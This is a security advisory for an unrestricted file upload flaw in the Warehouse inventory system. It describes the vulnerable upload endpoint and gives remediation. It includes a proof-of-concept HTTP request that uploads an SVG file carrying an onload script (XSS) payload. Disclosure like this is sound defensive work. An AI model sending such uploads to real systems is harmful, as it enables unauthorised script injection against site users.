# Warehouse — Unrestricted File Upload (WH-VULN-007)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT |
| **Type** | Unrestricted Upload |
| **CWE** | CWE-434 |
| **Authentication** | Low — any authenticated user |

## Summary

`POST /file/uploadFile` accepts any file extension and content type. The server preserves the original suffix in `createNewFileName()` (UUID + original extension) and writes to `UPLOAD_PATH/yyyy-MM-dd/`.

## Vulnerable code

**File:** `FileController.java:29-54`, `AppFileUtils.java:47-51`

No whitelist, no magic-byte validation. Spring `multipart` limit: 1MB.

## Proof of Concept

```http
POST /file/uploadFile HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryWHpoc7
Cookie: JSESSIONID=VALID_SESSION
Connection: close

------WebKitFormBoundaryWHpoc7
Content-Disposition: form-data; name="mf"; filename="poc.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
------WebKitFormBoundaryWHpoc7--


```

**Expected:** `{"path":"2026-06-10/XXXXXXXX.svg_temp"}`

## Impact

Upload of malicious content (SVG/HTML); combined with path misconfiguration or future web exposure could lead to XSS or code execution.

## Remediation

Extension whitelist (jpg/png/gif only); verify file magic bytes; store with content-neutral names.

## References

- `POC_VERIFICATION_REPORT.md` §7
